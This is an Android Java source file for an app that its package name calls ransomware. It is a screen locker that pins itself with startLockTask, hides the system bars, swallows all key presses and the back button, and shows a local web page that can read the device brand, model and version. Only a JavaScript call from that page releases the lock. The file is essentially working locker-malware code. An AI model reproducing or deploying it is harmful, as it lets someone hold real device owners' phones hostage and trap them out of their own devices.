package com.ariel.ransomware;

import android.app.Activity;
import android.os.Build;
import android.os.Bundle;
import android.webkit.JavascriptInterface;
import android.webkit.WebView;
import android.webkit.WebViewClient;
import android.view.KeyEvent;
import android.view.View;
import android.view.WindowManager;

public class MainActivity extends Activity {
    private WebView webView;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        
        getWindow().addFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON);
        getWindow().getDecorView().setSystemUiVisibility(
                View.SYSTEM_UI_FLAG_IMMERSIVE_STICKY
                | View.SYSTEM_UI_FLAG_LAYOUT_STABLE
                | View.SYSTEM_UI_FLAG_LAYOUT_HIDE_NAVIGATION
                | View.SYSTEM_UI_FLAG_LAYOUT_FULLSCREEN
                | View.SYSTEM_UI_FLAG_HIDE_NAVIGATION
                | View.SYSTEM_UI_FLAG_FULLSCREEN);

        webView = new WebView(this);
        webView.getSettings().setJavaScriptEnabled(true);
        webView.getSettings().setDomStorageEnabled(true);
        webView.getSettings().setMediaPlaybackRequiresUserGesture(false); 
        webView.setWebViewClient(new WebViewClient());
        
        webView.addJavascriptInterface(new DeviceInfo(), "AndroidDevice");
        webView.loadUrl("file:///android_asset/index.html");
        setContentView(webView);
    }

    // Pinning (Nge-lock layar)
    @Override
    protected void onResume() {
        super.onResume();
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
            startLockTask();
        }
    }

    public class DeviceInfo {
        @JavascriptInterface public String getBrand() { return Build.BRAND; }
        @JavascriptInterface public String getModel() { return Build.MODEL; }
        @JavascriptInterface public String getAndroidVersion() { return Build.VERSION.RELEASE; }
        
        @JavascriptInterface 
        public void tutupAplikasi() {
            runOnUiThread(() -> {
                // Lepas pinning, terus close. GA ADA WIPE DATA!
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
                    stopLockTask();
                }
                finishAffinity();
                System.exit(0);
            });
        }
    }

    @Override
    public boolean onKeyDown(int keyCode, KeyEvent event) {
        return true; 
    }

    @Override
    public void onBackPressed() {}
}
